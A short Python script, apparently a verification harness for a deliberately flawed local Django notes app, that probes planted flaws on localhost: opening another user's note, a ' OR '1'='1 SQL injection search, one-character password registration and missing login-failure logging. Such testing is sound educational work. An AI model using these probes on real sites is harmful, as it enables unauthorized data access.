import re
import requests

base = "http://127.0.0.1:8000"
s = requests.Session()


def token(page):
    return re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)


# login as alice
p = s.get(base + "/login/")
r = s.post(
    base + "/login/",
    data={"csrfmiddlewaretoken": token(p.text), "username": "alice", "password": "alicepass123"},
    allow_redirects=True,
)
print("login alice:", r.status_code, "Logged in as alice" in r.text)

# FLAW 1: alice opens bob's note #3
r = s.get(base + "/notes/3/")
print("FLAW1 alice->bob note 3:", r.status_code, "Bob's secret plan" in r.text,
      "| owner bob shown:", "Owner: bob" in r.text)

# FLAW 3: SQLi search
r = s.get(base + "/search/", params={"q": "' OR '1'='1"})
n = r.text.count('class="note"')
print("FLAW3 injection search returns note blocks:", n, "(expect 4 = all notes)")

# FLAW 4: register with 1-char password
s2 = requests.Session()
p = s2.get(base + "/register/")
r = s2.post(
    base + "/register/",
    data={"csrfmiddlewaretoken": token(p.text), "username": "mallory-test",
          "password1": "a", "password2": "a"},
    allow_redirects=True,
)
print("FLAW4 register pw 'a':", r.status_code, "Welcome, mallory-test" in r.text)

# FLAW 5: failed logins, then check for a log file
import subprocess
out = subprocess.run(
    ["python3", "demo_logins.py", base, "alice", "wrongpassword", "3"],
    capture_output=True, text=True,
)
print(out.stdout.strip())
print("FLAW5 logs dir exists:", __import__("os").path.exists("logs"))
